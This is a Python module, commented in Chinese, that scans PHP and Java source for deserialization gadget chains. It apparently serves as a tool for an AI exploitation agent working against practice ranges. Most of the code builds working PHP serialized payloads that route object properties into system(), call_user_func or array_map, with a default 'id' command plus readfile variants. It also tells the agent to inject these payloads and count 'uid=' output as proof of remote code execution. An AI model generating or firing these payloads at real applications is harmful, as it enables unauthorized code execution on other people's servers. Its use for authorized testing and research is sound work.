# -*- coding: utf-8 -*-
"""POP gadget 扫描：反序列化已确认后，从源码里找"魔术方法 → 危险调用"的可控链。

只做静态提取，不执行目标代码；输出候选类、魔术方法、sink、可序列化属性与
候选 payload（PHP serialize 字符串），交给 ``confirm_deser`` 做真实验证。

设计原则（2026-12-13）：
- 不内置任何靶场/框架的类名与 payload（known-chains.yaml 的教训）；
- 类名、方法、属性全部来自目标源码，payload 由属性名 + 值拼出来；
- 证据只认"读取响应里出现命令输出/标记"，500 或长度变化不算。
"""
from __future__ import annotations

import hashlib
import io
import os
import re
import tempfile
import zipfile
from typing import Any, Dict, Iterable, List, Tuple

# 魔术方法入口（反序列化时会被自动调用）
MAGIC = ("destruct", "wakeup", "toString", "call", "invoke", "get", "set", "sleep", "unserialize")

# 危险调用（按可利用性排序）
SINKS: List[Tuple[str, str]] = [
    ("call_user_func", r"call_user_func(?:_array)?\s*\("),
    ("command_exec", r"(?<![A-Za-z0-9_])(system|exec|shell_exec|passthru|popen|proc_open)\s*\("),
    ("eval", r"(?<![A-Za-z0-9_])(eval|assert)\s*\("),
    ("file_write", r"file_put_contents\s*\("),
    ("include", r"(?<![A-Za-z0-9_])(include|require)(_once)?\s*[\(\s'\"]"),
    ("file_read", r"(?<![A-Za-z0-9_])(file_get_contents|fopen|readfile|show_source)\s*\("),
]

_CLASS_RE = re.compile(
    r"(?:^|\n)\s*(?:abstract\s+|final\s+)?class\s+([A-Za-z_]\w*)"
    r"(?:\s+extends\s+([\w\\]+))?")
_TRAIT_RE = re.compile(r"(?:^|\n)\s*trait\s+([A-Za-z_]\w*)\s*\{")
_USE_TRAIT_RE = re.compile(r"\buse\s+([\w\\]+(?:\s*,\s*[\w\\]+)*)\s*;")
_PROP_MOD_RE = re.compile(r"\b(public|protected|private|var)\s+(?:static\s+)?\$(\w+)")
_IMPORT_RE = re.compile(r"^\s*use\s+([\w\\]+)(?:\s+as\s+\w+)?\s*;", re.M)
_NS_RE = re.compile(r"^\s*namespace\s+([\w\\]+)\s*;", re.M)
_PROP_RE = re.compile(r"(?:public|protected|private|var)\s+(?:static\s+)?\$(\w+)")
_METHOD_RE = re.compile(r"function\s+__(\w+)\s*\(([^)]*)\)\s*\{")
_THIS_RE = re.compile(r"\$this->(\w+)")
# 应用代码读对象属性的写法（排除方法调用与 $this-> 内部访问）：用来推断反序列化
# 对象会被读哪些字段，避免把字段名写死成某个靶场的 id/name。
_READ_RE = re.compile(r"(?<!this)->([A-Za-z_]\w*)\b(?!\s*\()")


def _brace_end(text: str, open_idx: int) -> int:
    """从 '{' 位置找匹配的 '}'（跳过字符串/注释的简化版，够 PHP 源码用）。"""
    depth = 0
    i = open_idx
    n = len(text)
    while i < n:
        c = text[i]
        if c in ("'", '"'):
            q = c
            i += 1
            while i < n and text[i] != q:
                if text[i] == "\\":
                    i += 1
                i += 1
        elif c == "/" and i + 1 < n and text[i + 1] == "*":
            j = text.find("*/", i + 2)
            i = n if j < 0 else j + 2
            continue
        elif c == "/" and i + 1 < n and text[i + 1] == "/":
            j = text.find("\n", i + 2)
            i = n if j < 0 else j
            continue
        elif c == "{":
            depth += 1
        elif c == "}":
            depth -= 1
            if depth == 0:
                return i
        i += 1
    return n - 1


def _iter_files(root: str, exts: Tuple[str, ...] = (".php", ".inc")) -> Iterable[Tuple[str, str]]:
    """返回 (相对路径, 文本)；zip 或目录。``exts`` 可切到 Java/构建文件。"""
    if os.path.isdir(root):
        for base, _, files in os.walk(root):
            for f in files:
                if not f.endswith(exts):
                    continue
                full = os.path.join(base, f)
                rel = os.path.relpath(full, root).replace("\\", "/")
                try:
                    yield rel, io.open(full, encoding="utf-8", errors="ignore").read()
                except Exception:  # noqa: BLE001
                    continue
        return
    try:
        z = zipfile.ZipFile(root)
    except Exception:  # noqa: BLE001
        return
    for name in z.namelist():
        if not name.endswith(exts):
            continue
        try:
            yield name.replace("\\", "/"), z.read(name).decode("utf-8", "ignore")
        except Exception:  # noqa: BLE001
            continue


def _iter_paths(root: str) -> Iterable[Tuple[str, Any]]:
    """只枚举文件，不读内容：目录给绝对路径，zip 给 ZipFile 句柄。"""
    if os.path.isdir(root):
        for base, _, files in os.walk(root):
            for f in files:
                full = os.path.join(base, f)
                yield os.path.relpath(full, root).replace("\\", "/"), full
        return
    try:
        z = zipfile.ZipFile(root)
    except Exception:  # noqa: BLE001
        return
    for name in z.namelist():
        if name.endswith("/"):
            continue
        yield name.replace("\\", "/"), z


def _read_entry(handle: Any, rel: str) -> str:
    if isinstance(handle, str):
        return io.open(handle, encoding="utf-8", errors="ignore").read()
    return handle.read(rel).decode("utf-8", "ignore")


def php_serialize_value(v: Any) -> str:
    if isinstance(v, bool):
        return f"b:{1 if v else 0};"
    if isinstance(v, int):
        return f"i:{v};"
    if isinstance(v, dict):
        body = "".join(
            f's:{len(str(k).encode("utf-8"))}:"{k}";{php_serialize_value(x)}'
            for k, x in v.items())
        return f"a:{len(v)}:{{{body}}}"
    s = str(v)
    return f's:{len(s.encode("utf-8"))}:"{s}";'


def php_serialize_object(cls: str, props: Dict[str, Any]) -> str:
    """最小 PHP 对象序列化（公有属性；支持数组值）。"""
    body = "".join(
        f's:{len(str(k).encode("utf-8"))}:"{k}";{php_serialize_value(v)}'
        for k, v in props.items()
    )
    return f'O:{len(cls.encode("utf-8"))}:"{cls}":{len(props)}:{{{body}}}'


_DYN_RE = re.compile(
    r"\$(\w+)\s*=\s*\$this->(\w+)\s*\[[^\]]*\]\s*;.{0,500}?\$\1\s*\(([^;]{0,200})\)", re.S)
_CALL_PROP_RE = re.compile(r"\$this->(\w+)")


def _methods_of(body: str) -> Dict[str, str]:
    """把类/trait 体拆成 ``方法名 -> 方法体``（含非魔术方法，供调用图使用）。"""
    out: Dict[str, str] = {}
    for m in re.finditer(r"function\s+(\w+)\s*\([^)]*\)\s*\{", body):
        start = body.find("{", m.end() - 1)
        if start < 0:
            continue
        out[m.group(1)] = body[start:_brace_end(body, start) + 1]
    return out


def _reachable_methods(methods: Dict[str, Tuple[str, Dict[str, Any]]]) -> List[str]:
    """从魔术方法出发，沿 ``$this->x(`` / ``self::x(`` 调用图求可达方法。

    反序列化只能从魔术方法进入，所以“被魔术方法间接调用”是判断某段动态调用
    是否可达的通用依据，不需要认识具体框架的 accessor 名字。``methods`` 是
    合并后的 ``方法名 -> (方法体, 声明类)``（含 trait/父类的方法）。
    """
    magic = {m for m in methods
             if m.startswith("__") and m[2:] in MAGIC}
    reach = set(magic)
    todo = list(reach)
    for _ in range(128):
        if not todo:
            break
        cur = todo.pop()
        mb = (methods.get(cur) or ("", {}))[0]
        for callee in re.findall(r"(?:\$this->|self::|static::)(\w+)\s*\(", mb):
            if callee in methods and callee not in reach:
                reach.add(callee)
                todo.append(callee)
    return [m for m in reach]


def _merged_methods(records: List[Dict[str, Any]], rec: Dict[str, Any]) -> Dict[str, Tuple[str, Dict[str, Any]]]:
    """合并本类 + 使用的 trait + 祖先类的方法（调用图要跨 trait/继承才完整）。"""
    out: Dict[str, Tuple[str, Dict[str, Any]]] = {}

    def _add(r: Dict[str, Any]) -> None:
        for name, body in _methods_of(r.get("body") or "").items():
            out.setdefault(name, (body, r))

    cur = rec
    for _ in range(8):
        _add(cur)
        for t in cur.get("traits") or []:
            tr = next((r for r in records
                       if r.get("kind") == "trait" and r.get("name") == t), None)
            if tr:
                _add(tr)
        parent = _resolve_parent(records, str(cur.get("parent") or ""),
                                 cur.get("ns") or "", cur.get("imports") or [])
        if not parent:
            break
        cur = parent
    return out


def _payload_keys(reads: List[str], rec: Dict[str, Any], data_prop: str,
                  cap: int = 16) -> List[str]:
    """payload 里给对象填哪些字段名：优先用源码里真实读过的属性名，其次类默认数组。"""
    keys = [k for k in reads if k and k != "_"][:cap]
    if keys:
        return keys
    m = re.search(rf"\${re.escape(data_prop)}\s*=\s*\[(.{{0,800}}?)\]", rec.get("body") or "", re.S)
    if m:
        keys = re.findall(r"['\"](\w+)['\"]\s*=>", m.group(1))[:cap]
    return keys


def _strip_php(text: str) -> str:
    """去掉 PHP 注释与字符串字面量，避免把字符串里的 ``->xxx`` 当成真实属性读取。"""
    out: List[str] = []
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        if c == "/" and i + 1 < n and text[i + 1] == "*":
            j = text.find("*/", i + 2)
            i = n if j < 0 else j + 2
            out.append(" ")
        elif (c == "/" and i + 1 < n and text[i + 1] == "/") or c == "#":
            j = text.find("\n", i + 1)
            i = n if j < 0 else j
            out.append("\n")
        elif c in ("'", '"'):
            q = c
            i += 1
            while i < n and text[i] != q:
                if text[i] == "\\":
                    i += 1
                i += 1
            i += 1
            out.append('""')
        else:
            out.append(c)
            i += 1
    return "".join(out)


def _collect_reads(text: str, counts: Dict[str, int]) -> None:
    """统计应用代码里出现过的属性读取名（vendor 由调用方排除）。"""
    for name in _READ_RE.findall(_strip_php(text)):
        if name and not name.startswith("__"):
            counts[name] = counts.get(name, 0) + 1


def _prop_mod(records: List[Dict[str, Any]], rec: Dict[str, Any], prop: str) -> Tuple[str, str]:
    """沿继承链 + trait 找属性可见性与声明类（private 名字要用声明类名）。"""
    cur = rec
    for _ in range(8):
        mod = (cur.get("modifiers") or {}).get(prop)
        if mod:
            return ("public" if mod == "var" else mod), str(cur.get("full") or cur.get("name") or "")
        for t in cur.get("traits") or []:
            tr = next((r for r in records
                       if r.get("kind") == "trait" and r.get("name") == t), None)
            tmod = (tr.get("modifiers") or {}).get(prop) if tr else None
            if tmod:
                # trait 的属性在 PHP 里算“使用它的类”的私有属性
                return ("public" if tmod == "var" else tmod), str(cur.get("full") or cur.get("name") or "")
        nxt = _resolve_parent(records, cur.get("parent") or "",
                              cur.get("ns") or "", cur.get("imports") or [])
        if not nxt:
            break
        cur = nxt
    return "public", str(rec.get("full") or rec.get("name") or "")


def _resolve_parent(records: List[Dict[str, Any]], parent: str,
                    ns_name: str = "", imports: List[str] | None = None) -> Dict[str, Any]:
    """按名字解析父类：import 全名 → 同命名空间 → 短名兜底。"""
    if not parent:
        return {}
    short = parent.split("\\")[-1]
    cands = [r for r in records if (r.get("name") or "") == short]
    if not cands:
        return {}
    if "\\" in parent:
        exact = [r for r in cands if (r.get("full") or "").endswith(parent)]
        return exact[0] if exact else cands[0]
    for imp in imports or []:
        if imp.split("\\")[-1] == short:
            exact = [r for r in cands if (r.get("full") or "") == imp]
            if exact:
                return exact[0]
    if ns_name:
        same = [r for r in cands if (r.get("full") or "").startswith(ns_name + "\\")]
        if same:
            return same[0]
    return cands[0]


def _method_at(body: str, pos: int) -> str:
    """返回 pos 所在方法名（取最近的 function 声明）。"""
    name = ""
    for mm in re.finditer(r"function\s+(\w+)\s*\(", body[:pos]):
        name = mm.group(1)
    return name


def _dynamic_candidates(records: List[Dict[str, Any]], command: str,
                        reads: List[str] | None = None,
                        paths: List[str] | None = None,
                        limit: int = 6) -> List[Dict[str, Any]]:
    """找「$closure = $this->prop[...]; $closure(...)」型动态调用，并生成可实例化类的 payload。

    这类链跨类（trait/父类），单看魔术方法扫不到；模型读取属性时触发，属于
    反序列化后“读字段即执行”的常见形态。是否可达由调用图判断（魔术方法 →
    ``$this->x(`` / ``self::x(`` 间接调用，跨继承与 trait），字段名取自源码里
    真实读取过的属性名，不写死框架的 accessor 名或靶场的字段名。
    """
    out: List[Dict[str, Any]] = []
    for rec in records:
        if rec.get("kind") != "class":
            continue
        methods = _merged_methods(records, rec)
        if not methods:
            continue
        for meth in _reachable_methods(methods):
            body = methods[meth][0]
            m = _DYN_RE.search(body)
            if not m:
                continue
            arr_prop, args = m.group(2), m.group(3)
            # 动态调用的第二个参数必须是对象里的另一个属性（数组），
            # 这样才能用 array_map(callable, 数组) 把 payload 值变成回调/命令。
            used = [p for p in _CALL_PROP_RE.findall(args) if p != arr_prop]
            if not used:
                continue
            data_prop = used[0]
            keys = _payload_keys(reads or [], rec, data_prop)
            if not keys:
                continue
            tok = "marked" + hashlib.sha1(
                f"{rec.get('full')}|{arr_prop}|{meth}".encode()).hexdigest()[:8]
            # 不带引号，Windows cmd 与 Linux sh 都能执行。
            code = f"echo {tok};" + (f" {command}" if command else "")
            # 读到任一字段 n 时，$closure = withAttr[n] = "array_map"，
            # $value = data[n]（回调名），data 数组里的命令/路径逐个被执行：
            #   array_map("system", data) / array_map("readfile", data)
            # 因此把每个字段都填成可执行的值，只留一个字段放真实命令/路径——只要应用
            # 先读到任意一个字段，载荷就会执行；不依赖具体字段名叫什么。
            payload_key = keys[-1]
            # 其余字段填 "system"：应用读到哪个字段，就用它的值当 array_map 的
            # 回调（array_map("system", $this->data)），data 数组里的元素正是命令。
            # 读到的若是放真实命令的字段，回调变成命令串会报非法回调，这也只会让
            # 该候选失败，不会破坏基线。
            data_vals: Dict[str, Any] = {k: "system" for k in keys}
            data_vals[payload_key] = code
            variants = [("cmd", data_vals, 7)]
            if paths:
                # readfile 每个元素都读一个存在的路径，避免 warning 破坏 JSON。
                fv: Dict[str, Any] = {k: paths[i % len(paths)] for i, k in enumerate(keys)}
                variants.append(("file", fv, 6))
            for suffix, dv, score in variants:
                vals = {data_prop: dv, arr_prop: {k: "array_map" for k in keys}}
                props: Dict[str, Any] = {}
                for prop, val in vals.items():
                    mod, decl = _prop_mod(records, rec, prop)
                    if mod == "protected":
                        props[f"\x00*\x00{prop}"] = val
                    elif mod == "private":
                        props[f"\x00{decl}\x00{prop}"] = val
                    props.setdefault(prop, val)
                payload = php_serialize_object(rec.get("full") or rec.get("name"), props)
                cid = hashlib.sha1(
                    f"{rec.get('full')}|dyn|{arr_prop}|{suffix}".encode()).hexdigest()[:10]
                out.append({
                    "id": cid, "class": rec.get("full") or rec.get("name"),
                    "entry": meth, "sink": "dynamic_call",
                    "file": rec.get("file"), "line": rec.get("line"),
                    "props": [data_prop, arr_prop],
                    "values": {data_prop: dv, arr_prop: "array_map"},
                    "payload": payload, "score": score, "marker": tok,
                    "variant": suffix,
                    "snippet": (f"$closure = $this->{arr_prop}[...]; "
                                f"$closure(..., $this->{data_prop})"),
                })
    return out


def _pick_sink(body: str) -> Tuple[str, str]:
    for name, pat in SINKS:
        m = re.search(pat, body, re.I)
        if m:
            return name, m.group(0)
    return "", ""


def _values_for(sink: str, method_body: str, used: List[str], command: str) -> Dict[str, str]:
    """按 sink 形态给属性填值：回调 → system；命令 → command；写文件 → 路径/内容。"""
    vals = {p: "marker" for p in used}
    if sink == "call_user_func":
        m = re.search(r"call_user_func(?:_array)?\s*\(\s*\$this->(\w+)\s*,\s*\$this->(\w+)", method_body)
        if m:
            vals[m.group(1)] = "system"
            vals[m.group(2)] = command
        else:
            # 位置推断：call_user_func($a, $b) 的第一个属性当回调、第二个当命令，
            # 不按属性名猜（避免写死框架/靶场字段名）。
            vals[used[0]] = "system"
            if len(used) > 1:
                vals[used[1]] = command
    elif sink == "command_exec":
        m = re.search(r"(system|exec|shell_exec|passthru|popen|proc_open)\s*\(\s*\$this->(\w+)", method_body)
        if m:
            vals[m.group(2)] = command
        elif used:
            vals[used[0]] = command
    elif sink == "file_write":
        m = re.search(r"file_put_contents\s*\(\s*\$this->(\w+)\s*,\s*\$this->(\w+)", method_body)
        if m:
            vals[m.group(1)] = "marker.txt"
            vals[m.group(2)] = command
    return vals


def _resolve_root(root: str) -> str:
    """把 LLM 常见的 ``$env:TEMP/...``、``%TEMP%\\...`` 还原成真实路径。"""
    r = (root or "").strip().strip("'\"")
    if not r:
        return ""
    temp = tempfile.gettempdir()
    for token in ("$env:TEMP", "$env:TMP", "$env:USERPROFILE", "%TEMP%", "%TMP%"):
        if token.lower() in r.lower():
            r = re.sub(re.escape(token), lambda _m: temp, r, flags=re.IGNORECASE)
    return os.path.expandvars(os.path.expanduser(r))


_JAVA_SINKS = (
    ("Runtime.getRuntime().exec", "command_exec"),
    ("ProcessBuilder", "command_exec"),
    ("new ProcessBuilder", "command_exec"),
    ("InitialContext", "jndi"),
    (".lookup(", "jndi"),
    ("readObject", "deserialize"),
    ("ObjectInputStream", "deserialize"),
    ("ScriptEngine", "eval"),
    ("getRuntime", "command_exec"),
)

# 只做“依赖是否存在”的事实陈述，不在这里内置利用链。
_JAVA_LIBS = (
    ("commons-collections", "CommonsCollections"),
    ("commons-beanutils", "CommonsBeanutils"),
    ("commons-logging", "CommonsBeanutils"),
    ("fastjson", "Fastjson"),
    ("shiro", "Shiro"),
    ("xstream", "XStream"),
    ("snakeyaml", "SnakeYAML"),
    ("c3p0", "C3P0"),
    ("hibernate", "Hibernate"),
    ("groovy", "Groovy"),
    ("rome", "ROME"),
)


def scan_java(root: str, *, limit: int = 8, command: str = "id") -> Dict[str, Any]:
    """静态扫描 Java 源码/依赖：readObject 入口 → 危险调用，以及可用 gadget 依赖。

    Java 没有“构造 payload”的静态办法（需要完整对象图/构造器），所以这里只给
    事实：哪些类实现了 Serializable 且有 readObject，入口里调了什么 sink，源码/依赖
    里有没有已知 gadget 库。下一步由 agent 决定用外部构造器还是改走别的链。
    """
    root = _resolve_root(root)
    if not root or not (os.path.isdir(root) or os.path.isfile(root)):
        return {"ok": False, "error": f"源码路径不存在: {root}", "candidates": []}
    cands: List[Dict[str, Any]] = []
    read_classes: Dict[str, Dict[str, Any]] = {}
    deps: Dict[str, str] = {}
    java_files = php_files = 0
    for rel, handle in _iter_paths(root):
        low = rel.lower()
        if low.endswith(".php"):
            php_files += 1
            continue
        if not low.endswith(".java"):
            if "/lib/" in low or low.endswith(".jar") or low.endswith("pom.xml") \
                    or low.endswith("build.gradle"):
                for token, label in _JAVA_LIBS:
                    if token in low:
                        deps.setdefault(label, rel)
            continue
        java_files += 1
        try:
            txt = _read_entry(handle, rel)
        except Exception:  # noqa: BLE001
            continue
        for token, label in _JAVA_LIBS:
            if token in txt.lower():
                deps.setdefault(label, rel)
        for cm in re.finditer(r"(?:class|interface)\s+([A-Za-z_$][\w$]*)", txt):
            cls = cm.group(1)
            line = txt.count("\n", 0, cm.start()) + 1
            blob = txt[cm.start():]
            has_ro = "readObject" in blob or "readResolve" in blob
            if not has_ro:
                continue
            sinks = []
            for token, kind in _JAVA_SINKS:
                idx = blob.find(token)
                if idx >= 0:
                    sinks.append((kind, token, txt.count("\n", 0, cm.start() + idx) + 1))
            read_classes[cls] = {"file": rel, "line": line, "sinks": sinks}
            for kind, token, sline in sinks[:2]:
                cid = hashlib.sha1(f"{cls}|{token}|{sline}".encode()).hexdigest()[:10]
                cands.append({
                    "id": cid, "class": cls, "entry": "readObject", "sink": kind,
                    "file": rel, "line": sline, "props": [], "values": {},
                    "payload": "", "language": "java",
                    "score": 3 if kind in ("command_exec", "jndi") else 1,
                    "snippet": f"{cls} readObject → {token}",
                    "note": ("Java 反序列化需要构造器/对象图；本候选只证明入口可到 sink，"
                             "payload 需外部工具或自研构造"),
                })
    cands.sort(key=lambda c: (-int(c.get("score") or 0), c["file"], c["line"]))
    seen, out = set(), []
    for c in cands:
        key = (c["class"], c["sink"])
        if key in seen:
            continue
        seen.add(key)
        out.append(c)
        if len(out) >= max(1, int(limit or 8)):
            break
    return {
        "ok": True, "root": root, "language": "java",
        "php_files": php_files, "java_files": java_files,
        "total": len(cands), "candidates": out,
        "deps": deps,
        "next": ("readObject→sink 只说明入口链存在；payload 需要 ysoserial/自研构造器。"
                 "deps 里的库只作为事实，不代表可用；没有源码构造器就改走上传/文件读取等链。"),
    }


def scan(root: str, *, limit: int = 8, command: str = "id",
         paths: List[str] | None = None,
         language: str = "auto") -> Dict[str, Any]:
    """扫描源码根目录/zip，返回 gadget 候选（含 payload）。

    ``paths`` 可选：给出文件路径时额外生成 readfile 变体；不给就只生成命令变体，
    扫描器本身不假设任何靶场文件路径。
    ``language``：php/java/auto（auto 时源码里只有 .java 才走 Java 扫描）。
    """
    root = _resolve_root(root)
    if not root or not (os.path.isdir(root) or os.path.isfile(root)):
        return {"ok": False, "error": f"源码路径不存在: {root}", "candidates": []}

    lang = str(language or "auto").strip().lower()
    if lang in ("java", "auto"):
        try:
            java = scan_java(root, limit=limit, command=command)
        except Exception:  # noqa: BLE001
            java = {"ok": False}
        if lang == "java":
            return java if java.get("ok") else {"ok": False, "error": "java 扫描失败",
                                                "candidates": []}
        if java.get("ok") and java.get("java_files") and not java.get("php_files"):
            return java

    candidates: List[Dict[str, Any]] = []
    records: List[Dict[str, Any]] = []
    read_counts: Dict[str, int] = {}
    files = 0
    for rel, txt in _iter_files(root):
        files += 1
        if "/vendor/" not in ("/" + rel.lower()):
            _collect_reads(txt, read_counts)
        ns = _NS_RE.search(txt)
        ns_name = (ns.group(1) if ns else "").strip("\\")
        for cm in _CLASS_RE.finditer(txt):
            cls = cm.group(1)
            brace = txt.find("{", cm.end())
            if brace < 0:
                continue
            end = _brace_end(txt, brace)
            body = txt[brace:end + 1]
            props = list(dict.fromkeys(_PROP_RE.findall(body)))
            full = f"{ns_name}\\{cls}" if ns_name else cls
            traits: List[str] = []
            for grp in _USE_TRAIT_RE.findall(body):
                traits.extend(t.strip().split("\\")[-1] for t in grp.split(",") if t.strip())
            records.append({
                "kind": "class", "name": cls, "full": full, "ns": ns_name,
                "parent": (cm.group(2) or "").split("\\")[-1],
                "traits": traits,
                "props": props,
                "imports": _IMPORT_RE.findall(txt[:cm.start()]),
                "modifiers": {n: m for m, n in _PROP_MOD_RE.findall(body)},
                "body": body, "file": rel,
                "line": txt.count("\n", 0, cm.start()) + 1,
            })
            for mm in _METHOD_RE.finditer(body):
                magic = mm.group(1)
                if magic not in MAGIC:
                    continue
                m_end = _brace_end(body, body.find("{", mm.end()))
                m_body = body[mm.end():m_end + 1]
                sink, _pat = _pick_sink(m_body)
                if not sink:
                    continue
                used = list(dict.fromkeys(_THIS_RE.findall(m_body)))
                if not used:
                    continue
                line = txt.count("\n", 0, cm.start()) + 1
                vals = _values_for(sink, m_body, used, command)
                payload = php_serialize_object(full, {p: vals.get(p, command) for p in used})
                score = 0
                rel_l = "/" + rel.lower()
                # 通用排序信号：不在 vendor（第三方库通常不可控）里的类更值得先试；
                # 直接命令执行/回调类 sink 优先；__destruct/__wakeup 入口优先。
                if "/vendor/" in rel_l:
                    score -= 2
                else:
                    score += 1
                if sink in ("call_user_func", "command_exec", "eval"):
                    score += 2
                if magic in ("destruct", "wakeup"):
                    score += 1
                cid = hashlib.sha1(f"{full}|{magic}|{sink}|{line}".encode()).hexdigest()[:10]
                candidates.append({
                    "id": cid, "class": full, "entry": f"__{magic}",
                    "sink": sink, "file": rel, "line": line,
                    "props": used, "values": {p: vals.get(p) for p in used},
                    "payload": payload, "score": score,
                    "snippet": re.sub(r"\s+", " ", m_body)[:180],
                })
        # trait 也记一条：动态调用常写在 trait 里，由使用它的类实例化
        for tm in _TRAIT_RE.finditer(txt):
            tname = tm.group(1)
            brace = tm.end() - 1
            body = txt[brace:_brace_end(txt, brace) + 1]
            props = list(dict.fromkeys(_PROP_RE.findall(body)))
            full_t = f"{ns_name}\\{tname}" if ns_name else tname
            records.append({
                "kind": "trait", "name": tname, "full": full_t, "ns": ns_name,
                "parent": "", "traits": [], "props": props,
                "imports": _IMPORT_RE.findall(txt[:tm.start()]),
                "modifiers": {n: m for m, n in _PROP_MOD_RE.findall(body)},
                "body": body, "file": rel,
                "line": txt.count("\n", 0, tm.start()) + 1,
            })

    reads = [k for k, _ in sorted(read_counts.items(), key=lambda kv: (-kv[1], kv[0]))]
    dyn = _dynamic_candidates(records, command, reads=reads, paths=paths)
    if dyn:
        candidates.extend(dyn)

    candidates.sort(key=lambda c: (-int(c["score"]), c["file"]))
    seen, out = set(), []
    for c in candidates:
        key = (c["class"], c["entry"], c["sink"], c.get("variant", ""))
        if key in seen:
            continue
        seen.add(key)
        out.append(c)
        if len(out) >= max(1, int(limit or 8)):
            break
    return {
        "ok": True,
        "root": root,
        "language": "php",
        "php_files": files,
        "java_files": 0,
        "deps": {},
        "total": len(candidates),
        "candidates": out,
        "next": ("用 confirm_deser(payload=<候选 payload>) 写入再触发；"
                 "读取响应出现命令输出（如 uid=）或标记才算 RCE；"
                 "连续 2 个候选无输出就停，不要反复写库。"),
    }
